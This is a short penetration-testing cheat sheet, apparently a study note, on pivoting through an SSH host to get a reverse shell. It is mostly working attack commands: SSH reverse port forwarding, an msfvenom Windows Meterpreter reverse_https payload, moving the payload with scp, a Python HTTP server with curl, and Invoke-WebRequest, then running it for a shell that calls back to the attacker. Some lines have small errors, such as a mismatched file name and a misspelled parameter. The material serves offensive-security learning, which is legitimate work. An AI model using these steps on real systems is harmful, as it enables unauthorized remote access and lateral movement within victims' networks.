| Prerequisites                    |
| -------------------------------- |
| SSH on other machine             |
| User credentials for SSH service |

---

> [!NOTE] Description
> Once we have established a connection to the target host, we may need to get a reverse shell back to our localhost. To do this, we must transfer our payload to the target host, and forwarding must be set up on the pivot host.

# Setting Up Reverse Forwarding
Connect back to the pivot host. The `-R` command asks the pivot host to listen on `<InternalIPofPivotHost>:8080` and forward all incoming connections on port `8080` to our msfconsole listener on `0.0.0.0:8000` of our `attack host`:
```shell-session
ssh -R <InternalIPofPivotHost>:8080:0.0.0.0:8000 ubuntu@<ipAddressofTarget> -vN
```
# Creating The Payload
The payload must connect to the `<InternalIPofPivotHost>` on port 8080 (if port is is what the reverse forwarder is listening on):
```shell-session
msfvenom -p windows/x64/meterpreter/reverse_https lhost= <InternalIPofPivotHost> -f exe -o payload.exe LPORT=8080
```
# Moving Payloads 
First move the payload to the pivot host. Since SSH is running use SCP:
```shell-session
scp backupscript.exe ubuntu@<ipAddressofTarget>:~/
```
Alternatively create a server on localhost:
```
python3 -m http.server 9001
```
and grab the file from the pivot host:
```
curl http://<attack host>/payload.exe
```

Now connect to the target host and repeat the same steps to move the payload over there. If its a Windows host, you may need to run:
```
Invoke-WebRequest -Uri http://<pivot host>/payload.exe -Outile .\payload.exe
```
# Payload Execution
Execute the payload on the target machine. If the payload is executed as intended and attempts to connect back to our listener, we can see the logs from the pivot on the pivot host. If all is set up properly, we will receive a Meterpreter shell pivoted via the pivot host.